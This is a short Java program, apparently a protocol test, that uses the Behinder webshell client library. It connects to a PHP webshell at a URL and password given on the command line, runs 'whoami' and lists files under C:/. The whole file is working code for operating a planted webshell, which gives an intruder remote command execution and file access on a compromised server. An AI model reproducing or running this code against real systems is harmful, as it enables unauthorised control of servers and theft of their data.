import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

/** PHP 原生协议验证：type=php + 零字直连(php行 id=40) */
public class WirePhp2 {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", a[0]);
        sh.put("type", "php");
        sh.put("password", a[1]);
        sh.put("transProtocolId", Integer.parseInt(a[2]));
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        try { System.out.println("[1] doConnect = " + svc.doConnect()); }
        catch (Throwable t) { System.out.println("[1] doConnect ERR: " + t.getClass().getSimpleName() + " " + t.getMessage()); }
        try {
            JSONObject r = svc.runCmd("whoami", "C:/");
            System.out.println("[2] runCmd: status=" + r.optString("status") + " msg=[" + r.optString("msg").trim() + "]");
        } catch (Throwable t) { System.out.println("[2] runCmd ERR: " + t.getClass().getSimpleName() + " " + t.getMessage()); }
        try { System.out.println("[3] listFiles bytes=" + svc.listFiles("C:/").toString().length()); }
        catch (Throwable t) { System.out.println("[3] listFiles ERR: " + t.getClass().getSimpleName() + " " + t.getMessage()); }
    }
}
